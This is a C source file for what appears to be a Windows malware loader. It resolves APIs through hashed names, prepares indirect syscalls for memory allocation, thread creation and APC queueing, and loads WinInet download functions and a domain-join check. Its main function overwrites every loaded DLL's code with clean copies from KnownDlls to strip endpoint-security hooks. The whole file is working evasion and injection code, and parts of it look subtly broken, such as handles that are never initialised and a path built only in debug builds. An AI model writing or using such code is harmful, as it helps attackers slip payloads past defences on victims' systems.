#include "Include/HellsHall.h"
#include "Include/Structs.h"
#include "Include/Helper.h"
#ifdef _DEBUG
#include <stdio.h>
#endif

// Hashed values
#define NtAllocateVirtualMemory_CRC32    0x498165AA
#define NtProtectVirtualMemory_CRC32     0x17C9087B
#define NtCreateThreadEx_CRC32   0x6411D915
#define NtWaitForSingleObject_CRC32      0x3D93EDA4
#define NtQueueApcThread_CRC32   0x67399CDF
#define NtOpenSection_CRC32					0x7C850E30
#define NtMapViewOfSection_CRC32			0xB347A7C1
#define NtUnmapViewOfSection_CRC32			0x830A04FC
#define NtClose_CRC32						0x0EDFC5CB
#define NtDelayExecution_CRC32              0xB1CAFD37


// Init the global module list
BOOL InitModuleList(PMODULE_HANDLE_LIST g_ModuleList) {
	g_ModuleList->h_ndtll = GetModH(ntdll_HSH);
	g_ModuleList->h_kernel32 = GetModH(kernel32_HSH);
	g_ModuleList->h_user32 = GetModH(user32_HSH);

	if (g_ModuleList->h_ndtll == INVALID_HANDLE_VALUE || 
		g_ModuleList->h_kernel32 == INVALID_HANDLE_VALUE || 
		g_ModuleList->h_user32 == INVALID_HANDLE_VALUE)  {
		return FALSE;
	}

	g_ModuleList->init = TRUE;
	return TRUE;
}

// Used to setup windows apis dynamically at startup
BOOL InitAPILoader(API_LOADER* g_API, PMODULE_HANDLE_LIST g_ModuleList) {

	// LoadLibrary, first one to avoid forwarded funcs having to reload it
	g_API->pLoadLibraryA = CustomGetProcA(g_ModuleList->h_kernel32, LoadLibraryA_HSH);
	g_API->loadlibraryInit = TRUE;

	// Kernel32 Apis
	g_API->pHeapFree = (fnHeapFree)CustomGetProcA(g_ModuleList->h_kernel32, HeapFree_CRC32);
	g_API->pRtlAllocateHeap = (fnHeapAlloc)CustomGetProcA(g_ModuleList->h_ndtll, RtlAllocateHeap_CRC32);
	g_API->pGetProcessHeap = (fnGetProcessHeap)CustomGetProcA(g_ModuleList->h_kernel32, GetProcessHeap_CRC32);
	g_API->pLocalAlloc = (fnLocalAlloc)CustomGetProcA(g_ModuleList->h_kernel32, LocalAlloc_CRC32);
	g_API->pGetTickCount64 = (fnGetTickCount64)CustomGetProcA(g_ModuleList->h_kernel32, GetTickCount64_CRC32);
	g_API->pWsprintfW = (fnwsprintfW)CustomGetProcA(g_Modules.h_user32, wsprintfW_CRC32);

	// ntdll
	g_API->pLdrLoadDll = (fnLdrLoadDll)CustomGetProcA(g_ModuleList->h_ndtll, LdrLoadDll_HSH);

	// wininet
	g_API->pInternetOpenW = (fnInternetOpenW)CustomGetProcA(g_ModuleList->h_wininet, InternetOpenW_HSH);
	g_API->pInternetOpenUrlW = (fnInternetOpenUrlW)CustomGetProcA(g_ModuleList->h_wininet, InternetOpenUrlW_HSH);
	g_API->pHttpQueryInfoW = (fnHttpQueryInfoW)(CustomGetProcA(g_ModuleList->h_wininet, HttpQueryInfoW_HSH));
	g_API->pInternetCloseHandle = (fnInternetCloseHandle)CustomGetProcA(g_ModuleList->h_wininet, InternetCloseHandle_HSH);
	g_API->pInternetSetOptionW = (fnInternetSetOptionW)(CustomGetProcA(g_ModuleList->h_wininet, InternetSetOptionW_HSH));
	g_API->pInternetReadFile = (fnInternetReadFile)(CustomGetProcA(g_ModuleList->h_wininet, InternetReadFile_HSH));


	//netapi32
	g_API->pNetGetJoinInformation = (fnNetGetJoinInformation)CustomGetProcA(g_ModuleList->h_netapi32, NetGetJoinInformation_CRC32);
	g_API->pNetApiBufferFree = (fnNetApiBufferFree)CustomGetProcA(g_ModuleList->h_netapi32, NetApiBufferFree_CRC32);

	g_API->init = TRUE;
	return TRUE;
}

// this will be used to populate the 'g_Nt' structure by calling 'FetchNtSyscall'
BOOL InitializeNtSyscalls(PNTAPI_FUNC g_Nt) {

	if (!FetchNtSyscall(NtAllocateVirtualMemory_CRC32, &g_Nt->NtAllocateVirtualMemory)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtAllocateVirtualMemory \n");
#endif

		return FALSE;
	}
#ifdef _DEBUG
	printf("[+] Syscall Number Of NtAllocateVirtualMemory Is : 0x%0.2X \n\t\t>> Executing 'syscall' instruction Of Address : 0x%p\n", g_Nt->NtAllocateVirtualMemory.dwSSn, g_Nt->NtAllocateVirtualMemory.pSyscallInstAddress);
#endif

	if (!FetchNtSyscall(NtProtectVirtualMemory_CRC32, &g_Nt->NtProtectVirtualMemory)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtProtectVirtualMemory \n");
#endif
		return FALSE;
	}
#ifdef _DEBUG
	printf("[+] Syscall Number Of NtProtectVirtualMemory Is : 0x%0.2X \n\t\t>> Executing 'syscall' instruction Of Address : 0x%p\n", g_Nt->NtProtectVirtualMemory.dwSSn, g_Nt->NtProtectVirtualMemory.pSyscallInstAddress);
#endif

	if (!FetchNtSyscall(NtCreateThreadEx_CRC32, &g_Nt->NtCreateThreadEx)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtCreateThreadEx \n");
#endif
		return FALSE;
	}
#ifdef _DEBUG
	printf("[+] Syscall Number Of NtCreateThreadEx Is : 0x%0.2X \n\t\t>> Executing 'syscall' instruction Of Address : 0x%p\n", g_Nt->NtCreateThreadEx.dwSSn, g_Nt->NtCreateThreadEx.pSyscallInstAddress);
#endif

	if (!FetchNtSyscall(NtWaitForSingleObject_CRC32, &g_Nt->NtWaitForSingleObject)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtWaitForSingleObject \n");
#endif

		return FALSE;
	}
#ifdef _DEBUG
	printf("[+] Syscall Number Of NtWaitForSingleObject Is : 0x%0.2X \n\t\t>> Executing 'syscall' instruction Of Address : 0x%p\n", g_Nt->NtWaitForSingleObject.dwSSn, g_Nt->NtWaitForSingleObject.pSyscallInstAddress);
#endif
	if (!FetchNtSyscall(NtQueueApcThread_CRC32, &g_Nt->NtQueueApcThread)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtQueueApcThread \n");
#endif
		return FALSE;
	}
#ifdef _DEBUG
	printf("[+] Syscall Number Of NtQueueApcThread Is : 0x%0.2X \n\t\t>> Executing 'syscall' instruction Of Address : 0x%p\n", g_Nt->NtQueueApcThread.dwSSn, g_Nt->NtQueueApcThread.pSyscallInstAddress);
#endif
	if (!FetchNtSyscall(NtOpenSection_CRC32, &g_Nt->NtOpenSection)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtOpenSection \n");
#endif

		return FALSE;
	}
#ifdef _DEBUG
	printf("[+] Syscall Number Of NtOpenSection Is : 0x%0.2X \n\t\t>> Executing 'syscall' instruction Of Address : 0x%p\n", g_Nt->NtOpenSection.dwSSn, g_Nt->NtOpenSection.pSyscallInstAddress);
#endif

	if (!FetchNtSyscall(NtMapViewOfSection_CRC32, &g_Nt->NtMapViewOfSection)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtMapViewOfSection \n");
#endif
		return FALSE;
	}

	if (!FetchNtSyscall(NtUnmapViewOfSection_CRC32, &g_Nt->NtUnmapViewOfSection)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtUnmapViewOfSection \n");
#endif
		return FALSE;
	}

	if (!FetchNtSyscall(NtClose_CRC32, &g_Nt->NtClose)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtClose \n");
#endif
		return FALSE;
	}

	if (!FetchNtSyscall(NtDelayExecution_CRC32, &g_Nt->NtDelayExecution)) {
#ifdef _DEBUG
		printf("[!] Failed In Obtaining The Syscall Number Of NtDelayExecution \n");
#endif
		return FALSE;
	}

	g_Nt->isInit = TRUE;

	return TRUE;
}

BOOL UnhookAllDllsViaKnownDllsDir(PNTAPI_FUNC g_Nt) {

	PPEB                    pPeb						= NULL;
	PPEB_LDR_DATA           pLdrData					= NULL;
	PLDR_DATA_TABLE_ENTRY   pDataTableEntry				= NULL;
	HANDLE					hSection					= NULL;
	CONST WCHAR				szKnownDllsDir[]			= { L'\\', L'K', L'n', L'o', L'w', L'n', L'D', L'l', L'l', L's', L'\\', L'\00'};
	WCHAR					szFullDllPath[MAX_PATH]		= { 0 };
	UNICODE_STRING			UnicodeStr					= { 0 };
	OBJECT_ATTRIBUTES		ObjAttributes				= { 0 };
	PVOID					pBaseAddress				= NULL,
							pHookedNtdllTxt				= NULL,
							pNewNtdllTxt				= NULL;
	SIZE_T					sViewSize					= NULL,
							sNtdllTxtLength				= NULL,
							sNtdllTxtLength2			= NULL;
	PIMAGE_NT_HEADERS		pImgNtHdrs					= { 0 };
	PIMAGE_SECTION_HEADER	pImgSecHdr					= { 0 };
	DWORD					dwOldProtection				= 0x00;
	NTSTATUS				STATUS						= 0x00;
	HMODULE					hDllModule					= NULL;

	fnwsprintfW pwsprintfW = (fnwsprintfW)g_API.pWsprintfW;

	if ((PEB*)(pPeb = (PEB*)(__readgsqword(0x60)))->OSMajorVersion != 0x0A)
		return FALSE;

	if (!g_Nt->isInit)
		return FALSE;

	pLdrData			= (PPEB_LDR_DATA)(pPeb->LoaderData);
	pDataTableEntry		= (PLDR_DATA_TABLE_ENTRY)(pLdrData->InMemoryOrderModuleList.Flink->Flink);

	while (pDataTableEntry->FullDllName.Buffer) {

		_ZeroMemory(&UnicodeStr, sizeof(UNICODE_STRING));
		_ZeroMemory(&ObjAttributes, sizeof(OBJECT_ATTRIBUTES));
		_ZeroMemory(szFullDllPath, MAX_PATH);

		sViewSize = pBaseAddress = hSection = NULL;

		if (pDataTableEntry->FullDllName.Length < (MAX_PATH - sizeof(szKnownDllsDir))) {
#ifdef _DEBUG
			pwsprintfW(szFullDllPath, L"%s%s", szKnownDllsDir, pDataTableEntry->FullDllName.Buffer);
#endif
			RtlInitUnicodeString(&UnicodeStr, szFullDllPath);
			InitializeObjectAttributes(&ObjAttributes, &UnicodeStr, OBJ_CASE_INSENSITIVE, NULL, NULL);

			hDllModule = (HMODULE)(pDataTableEntry->InInitializationOrderLinks.Flink);
#ifdef _DEBUG
			printf("[DEBUG] Unhooking %ls [ 0x%p ]\n", szFullDllPath, hDllModule);
#endif


			SET_SYSCALL(g_Nt->NtOpenSection);
			if (!NT_SUCCESS((STATUS = RunSyscall(&hSection, SECTION_MAP_READ, &ObjAttributes)))) {
				if (STATUS != STATUS_OBJECT_NAME_NOT_FOUND)
#ifdef _DEBUG
					printf("[!] NtOpenSection Failed With Error: 0x%0.8X \n", STATUS);
#endif
				goto _END_OF_FUNC;
			}

			SET_SYSCALL(g_Nt->NtMapViewOfSection);
			if (!NT_SUCCESS(STATUS = RunSyscall(hSection, NtCurrentProcess(), &pBaseAddress, NULL, NULL, NULL, &sViewSize, ViewUnmap, NULL, PAGE_READONLY))) {
#ifdef _DEBUG
				printf("[!] NtMapViewOfSection Failed With Error: 0x%0.8X \n", STATUS);
#endif

				goto _END_OF_FUNC;
			}

			pImgNtHdrs = (PIMAGE_NT_HEADERS)((ULONG_PTR)hDllModule + ((PIMAGE_DOS_HEADER)hDllModule)->e_lfanew);
			if (pImgNtHdrs->Signature != IMAGE_NT_SIGNATURE)
				goto _END_OF_FUNC;

			pImgSecHdr = IMAGE_FIRST_SECTION(pImgNtHdrs);
			for (int i = 0; i < pImgNtHdrs->FileHeader.NumberOfSections; i++) {

				// same as strcmp(pSectionHeader[i].Name, ".text") == 0
				if ((*(ULONG*)pImgSecHdr[i].Name | 0x20202020) == 'xet.') {

					pHookedNtdllTxt = (PVOID)((ULONG_PTR)hDllModule + pImgSecHdr[i].VirtualAddress);
					pNewNtdllTxt = (PVOID)((ULONG_PTR)pBaseAddress + pImgSecHdr[i].VirtualAddress);
					sNtdllTxtLength = sNtdllTxtLength2 = (SIZE_T)pImgSecHdr[i].Misc.VirtualSize;
					break;
				}
			}

			if (!pHookedNtdllTxt || !pNewNtdllTxt || !sNtdllTxtLength)
				goto _END_OF_FUNC;

			SET_SYSCALL(g_Nt->NtProtectVirtualMemory);
			if (!NT_SUCCESS((STATUS = RunSyscall(NtCurrentProcess(), &pHookedNtdllTxt, &sNtdllTxtLength, PAGE_EXECUTE_READWRITE, &dwOldProtection)))) {
#ifdef _DEBUG
				printf("[!] NtProtectVirtualMemory [%d] Failed With Error: 0x%0.8X \n", __LINE__, STATUS);
#endif

				goto _END_OF_FUNC;
			}

			MemCopy(pHookedNtdllTxt, pNewNtdllTxt, sNtdllTxtLength2);

			SET_SYSCALL(g_Nt->NtProtectVirtualMemory);
			if (!NT_SUCCESS((STATUS = RunSyscall(NtCurrentProcess(), &pHookedNtdllTxt, &sNtdllTxtLength, dwOldProtection, &dwOldProtection)))) {
#ifdef _DEBUG
				printf("[!] NtProtectVirtualMemory [%d] Failed With Error: 0x%0.8X \n", __LINE__, STATUS);
#endif

				goto _END_OF_FUNC;
			}

		}

_END_OF_FUNC:
		if (pBaseAddress) {
			SET_SYSCALL(g_Nt->NtUnmapViewOfSection);
			if (!NT_SUCCESS((RunSyscall(NtCurrentProcess(), pBaseAddress)))) {
#ifdef _DEBUG
				printf("[!] NtUnmapViewOfSection Failed With Error: 0x%0.8X \n", STATUS);
#endif
			}
		}
		if (hSection) {
			SET_SYSCALL(g_Nt->NtClose);
			if (!NT_SUCCESS((STATUS = RunSyscall(hSection)))) {
#ifdef _DEBUG
				printf("[!] NtClose [%d] Failed With Error: 0x%0.8X \n", __LINE__, STATUS);
#endif

			}
		}
		pDataTableEntry = *(PLDR_DATA_TABLE_ENTRY*)(pDataTableEntry);
	}

	return TRUE;
}